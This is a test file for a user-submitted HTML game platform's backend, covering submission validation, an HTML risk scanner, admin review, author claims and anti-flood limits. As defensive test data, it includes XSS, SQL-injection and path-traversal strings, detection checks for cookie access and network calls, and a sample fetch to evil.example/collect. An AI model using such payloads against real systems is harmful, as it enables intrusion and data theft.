// UGC 後端測試：純函數單元 + node:sqlite 模擬 D1 跑完整端點流程
// 跑法：node tools/test-ugc.mjs
import { DatabaseSync } from 'node:sqlite';
import {
  validateUgcSubmission, scanHtml, isValidUgcId, newUgcId, timingSafeEqualStr,
} from '../functions/_lib/ugc.js';
import { onRequestPost as submit } from '../functions/api/ugc/submit.js';
import { onRequestGet as list } from '../functions/api/ugc/list.js';
import { onRequestGet as game } from '../functions/api/ugc/game.js';
import {
  onRequestGet as reviewList, onRequestPost as reviewAct,
} from '../functions/api/ugc/review.js';
import { onRequestPost as claim } from '../functions/api/ugc/claim.js';
import { onRequestPost as statusPost, onRequestGet as statusGet } from '../functions/api/ugc/status.js';
import { onRequestGet as authorGet, onRequestPost as authorPost } from '../functions/api/ugc/author.js';
import { onRequestPost as update } from '../functions/api/ugc/update.js';
import { onRequestPost as stats } from '../functions/api/ugc/stats.js';
import { onRequestPost as report } from '../functions/api/ugc/report.js';
import { onRequestGet as reviewHtml } from '../functions/api/ugc/review-html.js';

let pass = 0, fail = 0;
const t = (name, cond) => { cond ? pass++ : fail++; console.log((cond ? 'PASS ' : 'FAIL ') + name); };

const pad = '喵'.repeat(80); // 撐過 200B 下限（UTF-8 每字 3B）
const goodHtml = `<!doctype html><html><body><canvas id="c"></canvas>`
  + `<script>const x=1;/*${pad}*/</script></body></html>`;
const good = { title: '接罐頭大師', author: '小明', source: 'claude-skill', html: goodHtml, rights_declared: true };
// 防洪後同一份 html 不能重投：成功投稿各用內容真不同的變體（獨特詞彙，非換數字）
const variantHtml = (n) => {
  // 用不同漢字組合造詞（正規化會去數字，只換數字不算不同內容）
  const pool = '貓罐頭夜市垃圾車拖鞋布丁月亮冰箱阿嬤廟口機車雨傘星星雲朵海邊山上河邊公園學校市場車站橋下巷口屋頂陽台窗邊門口桌上椅子杯子盤子筷子湯匙叉子刀子鍋子爐子火苗水滴冰塊雪花風車太陽';
  const words = Array.from({ length: 60 }, (_, i) => {
    const a = pool[(n * 31 + i * 7) % pool.length];
    const b = pool[(n * 17 + i * 11 + 3) % pool.length];
    const c = pool[(n * 13 + i * 5 + 9) % pool.length];
    return a + b + c + '玩法';
  });
  return `<!doctype html><html><body><canvas id="c"></canvas><p>${words.join(' ')}</p>`
    + `<script>const x=1;const theme${n}='${words.slice(0, 20).join('-')}';/*${pad}*/</script></body></html>`;
};
const goodN = (n, extra = {}) => ({ ...good, title: `接罐頭大師${n}`, html: variantHtml(n), ...extra });

// --- 單元：正常提交驗證 ---
const v = validateUgcSubmission(good);
t('normal submission ok', v.ok && v.title === '接罐頭大師' && v.flags.length === 0);
for (const s of ['gemini-skill', 'claude-skill', 'codex', 'chrome-extension', 'other']) {
  t(`source ${s} ok`, validateUgcSubmission({ ...good, source: s }).ok);
}
t('source whitelist rejects unknown', !validateUgcSubmission({ ...good, source: 'chatgpt' }).ok);
t('source whitelist rejects __proto__/constructor',
  !validateUgcSubmission({ ...good, source: '__proto__' }).ok
  && !validateUgcSubmission({ ...good, source: 'constructor' }).ok);
t('proto key in body rejected',
  !validateUgcSubmission(JSON.parse('{"__proto__":{},"title":"a","author":"b","source":"other","html":"' + 'x'.repeat(10) + '"}')).ok);
t('non-object body rejected', !validateUgcSubmission(null).ok && !validateUgcSubmission([]).ok);

// --- 單元：title/author ---
t('title empty rejected', !validateUgcSubmission({ ...good, title: '   ' }).ok);
t('title 41 chars rejected', !validateUgcSubmission({ ...good, title: '貓'.repeat(41) }).ok);
t('title 40 chars ok', validateUgcSubmission({ ...good, title: '貓'.repeat(40) }).ok);
const xss = validateUgcSubmission({ ...good, title: '<script>alert(1)</script>好玩' });
t('XSS title sanitized (no <>)', xss.ok && !/[<>]/.test(xss.title) && xss.title.includes('好玩'));
const ctrl = validateUgcSubmission({ ...good, author: '小\u0000明\u001F' });
t('author control chars stripped', ctrl.ok && ctrl.author === '小明');
t('author 21 chars rejected', !validateUgcSubmission({ ...good, author: 'a'.repeat(21) }).ok);
for (const name of ['焗米', '焗米本人', 'JUMI', 'JuMi Games', 'j u m i', 'ＪＵＭＩ',
  '官方小編', 'admin', 'Admin123', 'official', '管理員']) {
  t(`reserved author rejected: ${name}`,
    validateUgcSubmission({ ...good, author: name }).error === 'reserved_author');
}
t('normal author ok', validateUgcSubmission({ ...good, author: '橘貓愛好者' }).ok);

// --- 單元：html 大小與形狀 ---
const bigHtml = '<html><script>/*' + 'x'.repeat(201 * 1024) + '*/</script></html>';
t('oversize html rejected', validateUgcSubmission({ ...good, html: bigHtml }).error === 'html_too_large');
t('tiny html rejected', validateUgcSubmission({ ...good, html: '<html></html>' }).error === 'html_too_small');
t('non-html rejected', validateUgcSubmission({ ...good, html: 'x'.repeat(500) }).error === 'invalid_html');
t('canvas fragment ok', validateUgcSubmission({
  ...good, html: `<canvas></canvas><script>/*${pad}*/</script>`,
}).ok);

// --- 單元：scanHtml flags ---
t('scan clean html no flags', scanHtml(goodHtml).length === 0);
t('scan external_ref src', scanHtml('<img src="https://evil.example/x.png">').includes('external_ref'));
t('scan external_ref protocol-relative', scanHtml("<script src='//evil.example/x.js'>").includes('external_ref'));
t('scan external_ref css url/@import',
  scanHtml('<style>@import "https://evil.example/a.css";</style>').includes('external_ref')
  && scanHtml('<style>a{background:url(https://evil.example/b.png)}</style>').includes('external_ref'));
t('scan plain https text not external_ref', !scanHtml('<p>see https://example.com</p>').includes('external_ref'));
t('scan network_api fetch/ws/beacon',
  scanHtml("fetch('/x')").includes('network_api')
  && scanHtml('new WebSocket(u)').includes('network_api')
  && scanHtml('navigator.sendBeacon(u)').includes('network_api')
  && scanHtml('new XMLHttpRequest()').includes('network_api'));
t('scan storage separated from dangerous',
  scanHtml('localStorage.getItem(1)').includes('storage')
  && !scanHtml('localStorage.getItem(1)').includes('dangerous')
  && scanHtml('sessionStorage.setItem(1,2)').includes('storage')
  && !scanHtml('sessionStorage.setItem(1,2)').includes('dangerous'));
t('scan dangerous eval/cookie/open/location/parent',
  scanHtml('eval(x)').includes('dangerous')
  && scanHtml('document.cookie').includes('dangerous')
  && scanHtml('window.open(u)').includes('dangerous')
  && scanHtml("location='https://evil.example'").includes('dangerous')
  && scanHtml('top.location.href=u').includes('dangerous')
  && scanHtml('parent.postMessage(1)').includes('dangerous'));
t('scan form', scanHtml('<FORM action="/x">').includes('form'));
t('scan iframe/object/embed',
  scanHtml('<iframe src="x">').includes('iframe_embed')
  && scanHtml('<object data="x">').includes('iframe_embed')
  && scanHtml('<embed src="x">').includes('iframe_embed'));

// flags 非空不直接拒；external+network 同時出現直接拒
const extOnly = validateUgcSubmission({
  ...good, html: goodHtml.replace('</body>', '<img src="https://cdn.example/cat.png"></body>'),
});
t('external_ref alone pending-flagged not rejected', extOnly.ok && extOnly.flags.includes('external_ref'));
const netOnly = validateUgcSubmission({
  ...good, html: goodHtml.replace('const x=1;', "fetch('/api/scores')"),
});
t('network_api alone pending-flagged not rejected', netOnly.ok && netOnly.flags.includes('network_api'));
const combo = validateUgcSubmission({
  ...good,
  html: goodHtml.replace('const x=1;', "fetch('https://evil.example/collect')")
    .replace('</body>', '<img src="https://evil.example/p.png"></body>'),
});
t('external+network rejected', !combo.ok && combo.error === 'external_network');

// --- 單元：id 格式 / timing-safe ---
t('newUgcId format valid', isValidUgcId(newUgcId()) && newUgcId().length === 12);
for (const bad of ['', 'xyz', 'ABCDEF012345', 'abcdef01234', 'abcdef0123456',
  "abcdef012345' OR '1'='1", '../etc/passwd', null, 123]) {
  t(`invalid id rejected: ${JSON.stringify(bad)}`, !isValidUgcId(bad));
}
t('timingSafeEqualStr', await timingSafeEqualStr('secret-token', 'secret-token')
  && !(await timingSafeEqualStr('secret-token', 'secret-tokeX'))
  && !(await timingSafeEqualStr('short', 'much-longer-token'))
  && !(await timingSafeEqualStr('', '')));

// --- 整合：node:sqlite 模擬 D1 binding ---
function fakeD1() {
  const db = new DatabaseSync(':memory:');
  return {
    raw: db,
    prepare(sql) {
      const stmt = db.prepare(sql);
      const wrap = (args) => ({
        bind: (...a) => wrap(a),
        first: async () => stmt.get(...args) ?? null,
        all: async () => ({ results: stmt.all(...args) }),
        run: async () => ({ meta: { changes: Number(stmt.run(...args).changes) } }),
      });
      return wrap([]);
    },
  };
}
const req = (path, { method = 'GET', body, headers = {} } = {}) => new Request(
  'https://jumi-games.pages.dev' + path,
  { method, headers, body: body === undefined ? undefined : JSON.stringify(body) },
);
const ip = (n) => ({ 'cf-connecting-ip': `203.0.113.${n}` });

const DB = fakeD1();
const env = { DB };
const envAdmin = { DB, UGC_ADMIN_TOKEN: 'test-admin-token-0123456789' };

// submit 正常 + 不回顯 html
let res = await submit({ request: req('/api/ugc/submit', { method: 'POST', body: good, headers: ip(1) }), env });
let data = await res.json();
t('submit 201 pending', res.status === 201 && data.ok && data.status === 'pending' && isValidUgcId(data.id));
t('submit does not echo html', !JSON.stringify(data).includes('canvas'));
const firstId = data.id;
const firstClaim = data.claim_token;
t('submit returns claim_token', typeof firstClaim === 'string' && firstClaim.startsWith('jumi_claim_'));

// 同 IP 每日 3 件：第 2、3 件 ok，第 4 件 429
for (let i = 2; i <= 3; i++) {
  res = await submit({ request: req('/api/ugc/submit', { method: 'POST', body: goodN(i), headers: ip(1) }), env });
  t(`submit #${i} same ip ok`, res.status === 201);
}
res = await submit({ request: req('/api/ugc/submit', { method: 'POST', body: goodN(4), headers: ip(1) }), env });
t('submit #4 same ip 429', res.status === 429 && (await res.json()).error === 'rate_limited');
res = await submit({ request: req('/api/ugc/submit', { method: 'POST', body: goodN(5), headers: ip(2) }), env });
t('submit other ip ok', res.status === 201);
const secondId = (await res.json()).id;

// Origin 白名單 / body 上限 / 冒名（端點層）
res = await submit({ request: req('/api/ugc/submit', {
  method: 'POST', body: good, headers: { ...ip(3), origin: 'https://evil.example' },
}), env });
t('cross-origin submit 403', res.status === 403);
res = await submit({ request: req('/api/ugc/submit', {
  method: 'POST', body: goodN(6, { source: 'chrome-extension' }),
  headers: { ...ip(4), origin: 'chrome-extension://abcdefghijklmnopabcdefghijklmnop' },
}), env });
t('chrome-extension origin submit 201', res.status === 201);
res = await submit({ request: req('/api/ugc/submit', {
  method: 'POST', body: good, headers: { ...ip(5), origin: 'https://jumi-games.pages.dev.evil.example' },
}), env });
t('lookalike origin submit 403', res.status === 403);
res = await submit({ request: req('/api/ugc/submit', {
  method: 'POST', body: { ...good, html: bigHtml }, headers: ip(3),
}), env });
t('oversize html endpoint 400', res.status === 400);
res = await submit({ request: req('/api/ugc/submit', {
  method: 'POST', body: { ...good, html: '<html>' + 'x'.repeat(300 * 1024) + '</html>' }, headers: ip(3),
}), env });
t('body over 262144 endpoint 413', res.status === 413);
res = await submit({ request: req('/api/ugc/submit', {
  method: 'POST', body: { ...good, author: '焗米' }, headers: ip(3),
}), env });
t('impersonation endpoint 400', res.status === 400 && (await res.json()).error === 'reserved_author');

// pending 不公開：list 空、game 404、壞 id 400
res = await list({ request: req('/api/ugc/list'), env });
data = await res.json();
t('list empty before approval', res.status === 200 && data.games.length === 0);
res = await game({ request: req(`/api/ugc/game?id=${firstId}`), env });
t('pending game 404', res.status === 404);
res = await game({ request: req(`/api/ugc/game?id=${encodeURIComponent("x' OR '1'='1")}`), env });
t('injection id 400', res.status === 400);

// review：未設 token 503 / 錯 token 401 / 對 token 看清單（無 html 全文）
res = await reviewList({ request: req('/api/ugc/review'), env });
t('review unconfigured 503', res.status === 503 && (await res.json()).error === 'review_not_configured');
res = await reviewList({ request: req('/api/ugc/review', { headers: { 'x-ugc-admin-token': 'wrong' } }), env: envAdmin });
t('review wrong token 401', res.status === 401);
res = await reviewList({
  request: req('/api/ugc/review', { headers: { 'x-ugc-admin-token': envAdmin.UGC_ADMIN_TOKEN } }),
  env: envAdmin,
});
data = await res.json();
t('review list pending with flags/size, no html',
  res.status === 200 && data.pending.length === 5
  && data.pending.every(p => Array.isArray(p.flags) && p.size > 200 && !('html' in p) && !('ip_hash' in p)));

// approve → list 出現、game 200 + CSP 沙盒 headers
res = await reviewAct({
  request: req('/api/ugc/review', {
    method: 'POST', body: { id: firstId, action: 'approve' },
    headers: { 'x-ugc-admin-token': envAdmin.UGC_ADMIN_TOKEN },
  }),
  env: envAdmin,
});
t('approve ok', res.status === 200 && (await res.json()).status === 'approved');
res = await reviewAct({
  request: req('/api/ugc/review', {
    method: 'POST', body: { id: firstId, action: 'approve' },
    headers: { 'x-ugc-admin-token': envAdmin.UGC_ADMIN_TOKEN },
  }),
  env: envAdmin,
});
t('re-approve 409', res.status === 409);
res = await list({ request: req('/api/ugc/list?limit=999'), env });
data = await res.json();
t('list shows approved only, no html/ip_hash',
  data.games.length === 1 && data.games[0].id === firstId
  && !('html' in data.games[0]) && !('ip_hash' in data.games[0]));
res = await game({ request: req(`/api/ugc/game?id=${firstId}`), env });
const csp = res.headers.get('content-security-policy') || '';
t('approved game 200 html', res.status === 200 && (await res.text()).includes('<canvas'));
t('game CSP sandbox + connect-src none',
  csp.includes('sandbox allow-scripts') && csp.includes("connect-src 'none'")
  && csp.includes("default-src 'none'") && csp.includes("form-action 'none'")
  && !csp.includes('allow-same-origin'));
t('game headers nosniff/cache/content-type',
  res.headers.get('x-content-type-options') === 'nosniff'
  && res.headers.get('cache-control') === 'public, max-age=300'
  && res.headers.get('content-type').startsWith('text/html'));

// reject → 不公開
res = await reviewAct({
  request: req('/api/ugc/review', {
    method: 'POST', body: { id: secondId, action: 'reject' },
    headers: { 'x-ugc-admin-token': envAdmin.UGC_ADMIN_TOKEN },
  }),
  env: envAdmin,
});
t('reject ok', res.status === 200 && (await res.json()).status === 'rejected');
res = await game({ request: req(`/api/ugc/game?id=${secondId}`), env });
t('rejected game 404', res.status === 404);
res = await reviewAct({
  request: req('/api/ugc/review', {
    method: 'POST', body: { id: secondId, action: 'delete' },
    headers: { 'x-ugc-admin-token': envAdmin.UGC_ADMIN_TOKEN },
  }),
  env: envAdmin,
});
t('invalid action 400', res.status === 400);

// 全域 pending 上限 200（新 DB 灌滿）
const DB2 = fakeD1();
const env2 = { DB: DB2 };
res = await submit({ request: req('/api/ugc/submit', { method: 'POST', body: good, headers: ip(9) }), env: env2 });
t('cap-test first submit ok', res.status === 201);
const ins = DB2.raw.prepare(
  "INSERT INTO ugc_games (id,title,author,source,html,status,flags,ip_hash,created_at) VALUES (?,?,?,?,?,'pending','[]','x',?)",
);
for (let i = 0; i < 199; i++) {
  ins.run('f' + i.toString(16).padStart(11, '0'), 't', 'a', 'other', goodHtml, Math.floor(Date.now() / 1000));
}
res = await submit({ request: req('/api/ugc/submit', { method: 'POST', body: goodN(7, { author: '路人乙' }), headers: ip(10) }), env: env2 });
t('pending cap 200 -> 503', res.status === 503 && (await res.json()).error === 'pending_full');


// --- P1 作者系統：認領 → 狀態 → 更新 → 數據 → 檢舉下架 ---
res = await statusPost({ request: req('/api/ugc/status', { method: 'POST', body: { id: secondId } }), env });
t('status pending without token 403', res.status === 403);
res = await claim({ request: req('/api/ugc/claim', { method: 'POST', body: { id: firstId, claim_token: 'jumi_claim_wrong' } }), env });
t('claim wrong token 403', res.status === 403);
res = await claim({ request: req('/api/ugc/claim', { method: 'POST', body: { id: firstId, claim_token: firstClaim } }), env });
data = await res.json();
t('claim creates author', res.status === 200 && /^a-[a-f0-9]{8}$/.test(data.author_code) && data.author_key.startsWith('jumi_live_'));
const authorCode = data.author_code, authorKey = data.author_key;
res = await claim({ request: req('/api/ugc/claim', { method: 'POST', body: { id: firstId, claim_token: firstClaim } }), env });
t('re-claim by stranger 409', res.status === 409);
res = await claim({ request: req('/api/ugc/claim', { method: 'POST', body: { id: firstId, claim_token: firstClaim, author_key: authorKey } }), env });
t('re-claim by owner ok', res.status === 200 && (await res.json()).already_claimed === true);
res = await authorPost({ request: req('/api/ugc/author', { method: 'POST', body: { author_key: authorKey } }), env });
data = await res.json();
t('list my games', res.status === 200 && data.games.length === 1 && data.games[0].id === firstId);
res = await authorPost({ request: req('/api/ugc/author', { method: 'POST', body: { author_key: 'jumi_live_forged' } }), env });
t('list with forged key 401', res.status === 401);
res = await authorGet({ request: req(`/api/ugc/author?code=${authorCode}`), env });
data = await res.json();
t('author public page lists approved', res.status === 200 && data.games.length === 1 && !JSON.stringify(data).includes('key_hash'));
res = await authorGet({ request: req('/api/ugc/author?code=a-00000000'), env });
t('author unknown 404', res.status === 404);
res = await statusPost({ request: req('/api/ugc/status', { method: 'POST', body: { id: firstId, claim_token: firstClaim } }), env });
data = await res.json();
t('status with claim token', res.status === 200 && data.status === 'approved' && data.version === 1);

// 更新：非作者擋、作者新版待審、舊版照常、過審切換 v2
const v2Html = variantHtml(20).replace('const x=1', 'const x=2'); // 實質改版（只換數字會被 no_change 擋）
res = await update({ request: req('/api/ugc/update', { method: 'POST', body: { id: firstId, author_key: 'jumi_live_forged', html: v2Html, rights_declared: true } }), env });
t('update forged key 401', res.status === 401);
res = await update({ request: req('/api/ugc/update', { method: 'POST', body: { id: secondId, author_key: authorKey, html: v2Html, rights_declared: true } }), env });
t('update others game 403', res.status === 403);
res = await update({ request: req('/api/ugc/update', { method: 'POST', body: { id: firstId, author_key: authorKey, html: v2Html, rights_declared: true } }), env });
data = await res.json();
t('update enters pending_update', res.status === 200 && data.pending_update === true && data.version === 1);
res = await game({ request: req(`/api/ugc/game?id=${firstId}`), env });
t('old version still live during review', res.status === 200 && (await res.text()).includes('const x=1'));
res = await reviewAct({ request: req('/api/ugc/review', { method: 'POST', body: { id: firstId, action: 'approve' }, headers: { 'x-ugc-admin-token': envAdmin.UGC_ADMIN_TOKEN } }), env: envAdmin });
data = await res.json();
t('approve update swaps v2', res.status === 200 && data.version === 2);
res = await game({ request: req(`/api/ugc/game?id=${firstId}`), env });
t('new version live', res.status === 200 && (await res.text()).includes('const x=2'));

// 數據：塞 play_events 後聚合正確、他人看不到
DB.raw.exec("CREATE TABLE IF NOT EXISTS play_events (id INTEGER PRIMARY KEY AUTOINCREMENT, game TEXT, event TEXT, ip_hash TEXT DEFAULT '', utm_source TEXT DEFAULT '', utm_campaign TEXT DEFAULT '', created_at INTEGER)");
DB.raw.prepare("INSERT INTO play_events (game,event,ip_hash,utm_source,created_at) VALUES (?,?,?,?,?)")
  .run('ugc-' + firstId, 'game_started', 'h1', 'bluesky', Math.floor(Date.now() / 1000));
DB.raw.exec("CREATE TABLE IF NOT EXISTS play_events (id INTEGER PRIMARY KEY AUTOINCREMENT, game TEXT, event TEXT, ip_hash TEXT DEFAULT '', utm_source TEXT DEFAULT '', utm_campaign TEXT DEFAULT '', created_at INTEGER)");
DB.raw.prepare("INSERT INTO play_events (game,event,ip_hash,utm_source,created_at) VALUES (?,?,?,?,?)")
  .run('ugc-' + firstId, 'complete', 'h1', 'bluesky', Math.floor(Date.now() / 1000));
res = await stats({ request: req('/api/ugc/stats', { method: 'POST', body: { author_key: authorKey } }), env });
data = await res.json();
t('stats aggregate', res.status === 200 && data.games[0].started === 1 && data.games[0].complete === 1
  && data.games[0].by_utm_source[0].utm_source === 'bluesky' && !JSON.stringify(data).includes('h1'));
res = await stats({ request: req('/api/ugc/stats', { method: 'POST', body: { id: firstId, claim_token: 'jumi_claim_wrong' } }), env });
t('stats wrong claim 403', res.status === 403);

// 檢舉 → 下架 → 恢復
res = await report({ request: req('/api/ugc/report', { method: 'POST', body: { id: firstId, reason: '<script>侵權</script>' }, headers: ip(7) }), env });
t('report ok', res.status === 201);
res = await report({ request: req('/api/ugc/report', { method: 'POST', body: { id: firstId, reason: 'again' }, headers: ip(7) }), env });
t('report dup same ip deduped', res.status === 200 && (await res.json()).already_reported === true);
res = await reviewList({ request: req('/api/ugc/review', { headers: { 'x-ugc-admin-token': envAdmin.UGC_ADMIN_TOKEN } }), env: envAdmin });
data = await res.json();
t('review list includes reports sanitized', data.reports.length === 1 && !data.reports[0].reason.includes('<'));
res = await reviewAct({ request: req('/api/ugc/review', { method: 'POST', body: { id: firstId, action: 'takedown' }, headers: { 'x-ugc-admin-token': envAdmin.UGC_ADMIN_TOKEN } }), env: envAdmin });
t('takedown ok', res.status === 200 && (await res.json()).status === 'removed');
res = await game({ request: req(`/api/ugc/game?id=${firstId}`), env });
t('removed game 404', res.status === 404);
res = await list({ request: req('/api/ugc/list'), env });
t('removed game not in list', (await res.json()).games.length === 0);
res = await statusPost({ request: req('/api/ugc/status', { method: 'POST', body: { id: firstId, author_key: authorKey } }), env });
t('owner sees removed status', (await res.json()).status === 'removed');
res = await reviewAct({ request: req('/api/ugc/review', { method: 'POST', body: { id: firstId, action: 'restore' }, headers: { 'x-ugc-admin-token': envAdmin.UGC_ADMIN_TOKEN } }), env: envAdmin });
t('restore ok', res.status === 200);
res = await game({ request: req(`/api/ugc/game?id=${firstId}`), env });
t('restored game live', res.status === 200);

// 帶 author_key 投稿直接綁定；假鑰匙擋
res = await submit({ request: req('/api/ugc/submit', { method: 'POST', body: goodN(8, { author_key: authorKey }), headers: ip(8) }), env });
data = await res.json();
t('submit with author_key binds', res.status === 201 && data.author_code === authorCode);
res = await submit({ request: req('/api/ugc/submit', { method: 'POST', body: { ...good, author_key: 'jumi_live_forged' }, headers: ip(8) }), env });
t('submit forged author_key 401', res.status === 401);

// --- review-html：事前沙箱取待審全文（admin token 保護）---
const pendHtml = variantHtml(9);
res = await submit({ request: req('/api/ugc/submit', { method: 'POST', body: { ...good, title: '待審變體', html: pendHtml }, headers: ip(9) }), env });
const pendId = (await res.json()).id;
const rh = (headers, id = pendId) => reviewHtml({
  request: req(`/api/ugc/review-html?id=${id}`, { headers }), env: envAdmin,
});
res = await rh(ip(20));
t('review-html no token 401, no html', res.status === 401 && !(await res.text()).includes('canvas'));
res = await rh({ ...ip(20), 'x-ugc-admin-token': 'wrong' });
t('review-html wrong token 403, no html', res.status === 403 && !(await res.text()).includes('canvas'));
res = await rh({ ...ip(20), 'x-ugc-admin-token': envAdmin.UGC_ADMIN_TOKEN, origin: 'https://evil.example' });
t('review-html cross-origin 403', res.status === 403 && !(await res.text()).includes('canvas'));
res = await rh({ ...ip(20), 'x-ugc-admin-token': envAdmin.UGC_ADMIN_TOKEN });
data = await res.json();
t('review-html admin gets pending html', res.status === 200 && data.kind === 'new' && data.html === pendHtml);
res = await rh({ ...ip(20), 'x-ugc-admin-token': envAdmin.UGC_ADMIN_TOKEN }, firstId);
t('review-html approved game 409 no html', res.status === 409 && !(await res.text()).includes('canvas'));
res = await rh({ ...ip(20), 'x-ugc-admin-token': envAdmin.UGC_ADMIN_TOKEN }, 'zzzzzzzzzzzz');
t('review-html bad id 400', res.status === 400);
res = await rh({ ...ip(20), 'x-ugc-admin-token': envAdmin.UGC_ADMIN_TOKEN }, '0123456789ab');
t('review-html unknown id 404', res.status === 404);
const auditRows = DB.raw.prepare(
  "SELECT result, ip_hash FROM ugc_admin_audit WHERE action='fetch_pending_html' ORDER BY id"
).all();
t('review-html audit log records all attempts',
  auditRows.length === 7
  && auditRows.map(r => r.result).join(',') === 'no_token,bad_token,origin_blocked,ok,not_pending,bad_id,not_found'
  && auditRows.every(r => r.ip_hash.length === 64 && !r.ip_hash.includes('203.')));
// rate limit：同 IP 60 秒 30 次嘗試後 429（失敗也算，擋猜 token）
let lastStatus = 0;
for (let i = 0; i < 31; i++) {
  res = await rh({ ...ip(21), 'x-ugc-admin-token': 'wrong' });
  lastStatus = res.status;
}
t('review-html rate limit 429 after 30/min', lastStatus === 429);
res = await rh({ ...ip(22), 'x-ugc-admin-token': envAdmin.UGC_ADMIN_TOKEN });
t('review-html other ip unaffected by rate limit', res.status === 200);

// --- 防洪負向測試（2026-12-27：一萬個顧問丟訊息也不能洗版）---
import { classifyKind, htmlSimilarity } from '../functions/_lib/ugc.js';
const advisorHtml = (n) => variantHtml(100 + n).replace('</body>',
  '<p>KG全紅 staff-idle 文件孤島 監測中心 戰報 待審 假綠 審核通過率</p></body>');
t('classifyKind advisor letter = message', classifyKind('顧問戰', advisorHtml(1)) === 'message');
t('classifyKind normal game = null', classifyKind('接罐頭', variantHtml(3)) === null);
t('similarity same template high', htmlSimilarity(advisorHtml(1), advisorHtml(1).replace('文件孤島', '文件群島')) > 0.85);
t('similarity different games low', htmlSimilarity(variantHtml(3), variantHtml(4)) < 0.85);

const DB3 = fakeD1();
const env3 = { DB: DB3 };
const env3Admin = { DB: DB3, UGC_ADMIN_TOKEN: 'test-admin-token-0123456789' };
const floodIp = (i) => ({ 'cf-connecting-ip': `198.51.${(i >> 8) & 255}.${i & 255}` });
const submit3 = (body, i) => submit({ request: req('/api/ugc/submit', { method: 'POST', body, headers: floodIp(i) }), env: env3 });

// 1) 一萬個顧問縮小版：60 個不同作者/IP 的訊息型投稿，待審子上限 40 擋下後續
let msgOk = 0, msgBlocked = 0, lastMsgErr = '';
for (let i = 0; i < 60; i++) {
  res = await submit3({ title: `顧問來信`, author: `顧問${i}號`, source: 'gemini-skill', html: advisorHtml(i), rights_declared: true }, 1000 + i);
  if (res.status === 201) msgOk++;
  else { msgBlocked++; lastMsgErr = (await res.json()).error; }
}
t('message flood capped at 40 pending', msgOk === 40 && msgBlocked === 20 && lastMsgErr === 'message_queue_full');
// 訊息塞滿時真遊戲照樣進得去（保留格）
res = await submit3(goodN(50, { author: '真玩家' }), 2000);
t('real game still accepted during message flood', res.status === 201);
const realGameId = (await res.json()).id;

// 2) 同作者待審上限 5：換 IP 也沒用
let authorOk = 0;
for (let i = 0; i < 6; i++) {
  res = await submit3(goodN(60 + i, { author: '洪水甲' }), 3000 + i);
  if (res.status === 201) authorOk++;
}
t('same author pending cap 5 across IPs', authorOk === 5 && res.status === 429
  && (await res.json()).error === 'author_pending_full');
// 作者名換標點不重置額度
res = await submit3(goodN(70, { author: '洪 水 甲' }), 3100);
t('author name punctuation does not reset quota', res.status === 429);

// 3) 精確重複 + 近似重複
res = await submit3(goodN(50, { author: '抄襲者' }), 4000);
t('exact duplicate content blocked 409', res.status === 409
  && (await res.json()).error === 'duplicate_content');
res = await submit3({ ...goodN(60, { author: '洪水甲' }), title: '換個標題', html: variantHtml(60).replace('玩法', '遊玩') }, 4001);
t('near-duplicate same author blocked 409', res.status === 409
  && (await res.json()).error === 'duplicate_similar');

// 4) 待審分診：真遊戲排訊息型前面，queue 計數正確
res = await reviewList({ request: req('/api/ugc/review', { headers: { 'x-ugc-admin-token': env3Admin.UGC_ADMIN_TOKEN } }), env: env3Admin });
data = await res.json();
const firstMsgIdx = data.pending.findIndex(x => x.content_kind === 'message');
const realIdx = data.pending.findIndex(x => x.id === realGameId);
t('review triage: games before messages', realIdx >= 0 && firstMsgIdx > realIdx
  && data.pending.slice(0, firstMsgIdx).every(x => x.content_kind !== 'message'));
t('review queue counts', data.queue.message_last === 40 && data.queue.pending_total === data.pending.length
  && data.queue.message_pending_max === 40);

// 5) 列表曝光：核准一批訊息型+同作者多款，預設列表不被洗
const approve3 = (id, kind) => reviewAct({ request: req('/api/ugc/review', {
  method: 'POST', body: { id, action: 'approve', ...(kind ? { kind } : {}) },
  headers: { 'x-ugc-admin-token': env3Admin.UGC_ADMIN_TOKEN } }), env: env3Admin });
const msgIds = data.pending.filter(x => x.content_kind === 'message').slice(0, 10).map(x => x.id);
for (const id of msgIds) await approve3(id);
await approve3(realGameId);
res = await list({ request: req('/api/ugc/list?limit=50'), env: env3 });
data = await res.json();
t('default list excludes message kind', data.games.every(g => g.kind !== 'message')
  && data.games.some(g => g.id === realGameId) && data.message_total === 10 && data.message_included === 0);
res = await list({ request: req('/api/ugc/list?limit=50&include=message'), env: env3 });
data = await res.json();
t('include=message capped at 5 and 20%', data.message_included === 5
  && data.games.filter(g => g.kind === 'message').length === 5);
res = await game({ request: req(`/api/ugc/game?id=${msgIds[0]}`), env: env3 });
t('message direct link still playable', res.status === 200);
// classify 改回 game 後進預設列表；改回 message 後消失
res = await reviewAct({ request: req('/api/ugc/review', {
  method: 'POST', body: { id: msgIds[0], action: 'classify', kind: 'game' },
  headers: { 'x-ugc-admin-token': env3Admin.UGC_ADMIN_TOKEN } }), env: env3Admin });
t('classify action ok', res.status === 200 && (await res.json()).content_kind === 'game');
res = await list({ request: req('/api/ugc/list?limit=50'), env: env3 });
t('classified game enters default list', (await res.json()).games.some(g => g.id === msgIds[0]));

// 同作者曝光上限 3：直接塞 8 款同作者 approved
const insA = DB3.raw.prepare(
  "INSERT INTO ugc_games (id,title,author,author_key,source,html,status,flags,ip_hash,created_at,kind) VALUES (?,?,?,?,?,'x','approved','[]','x',?,'game')");
for (let i = 0; i < 8; i++) {
  insA.run('a' + i.toString(16).padStart(11, '0'), `洗版${i}`, '洗版王', '洗版王', 'other', Math.floor(Date.now() / 1000) + i);
}
res = await list({ request: req('/api/ugc/list?limit=50'), env: env3 });
data = await res.json();
t('list per-author exposure cap 3', data.games.filter(g => g.author === '洗版王').length === 3);

// 6) 更新限流：同作品 24h 第 4 次擋；內容沒變擋
res = await submit3(goodN(81, { author: '更新狂' }), 5001);
const updBody = await res.json();
res = await claim({ request: req('/api/ugc/claim', { method: 'POST', body: { id: updBody.id, claim_token: updBody.claim_token } }), env: env3 });
const updAuthor = await res.json();
const doUpdate = (html) => update({ request: req('/api/ugc/update', { method: 'POST',
  body: { id: updBody.id, author_key: updAuthor.author_key, html, rights_declared: true } }), env: env3 });
res = await doUpdate(variantHtml(90));
t('update #1 ok', res.status === 200);
res = await doUpdate(variantHtml(90));
t('update identical content 409 no_change', res.status === 409
  && (await res.json()).error === 'no_change');
res = await doUpdate(variantHtml(91));
t('update #2 ok', res.status === 200);
res = await doUpdate(variantHtml(92));
t('update #3 ok', res.status === 200);
res = await doUpdate(variantHtml(93));
t('per-game update cap 3/day', res.status === 429
  && (await res.json()).error === 'update_rate_limited');

